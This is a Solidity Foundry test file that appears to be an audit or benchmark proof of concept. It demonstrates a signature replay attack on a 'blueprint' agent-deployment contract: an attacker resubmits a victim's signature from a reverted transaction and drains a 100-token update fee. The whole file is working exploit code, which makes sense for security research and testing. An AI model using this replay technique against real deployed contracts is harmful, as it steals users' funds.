// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_456_L09_r1 is ExhibitHarness {
    address victim;
    address attacker = makeAddr("attacker");
    bytes32 projId;
    bytes32 reqId;
    string cfg = "configV1";
    bytes sig;

    function _setup() private {
        victim = vm.addr(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // admin setup
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // victim funds + normal approval for protocol fees
        mockToken.mint(victim, 300e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // victim creates agent (pays 100e18), request left in Issued status
        vm.prank(victim);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "app.crestal.network", address(mockToken)
        );
        projId = projectId;
    }

    function exploit() internal override {
        _setup();

        // victim signs the update intent
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xBEEF, digest);
        sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // victim broadcasts while request is still Issued -> tx reverts (stale state)
        vm.prank(victim);
        try blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projId, reqId, cfg, sig
        ) {
            revert("victim tx unexpectedly succeeded");
        } catch {}

        // worker picks up the deployment, making the signed action now valid
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projId, reqId);

        // attacker replays the captured signature from the reverted tx
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, reqId, cfg, sig);

        uint256 victimAfter = mockToken.balanceOf(victim);
        assertTrue(victimAfter < victimBefore, "no funds drained");
        assertEq(victimBefore - victimAfter, 100e18, "victim did not lose the update fee");
    }
}
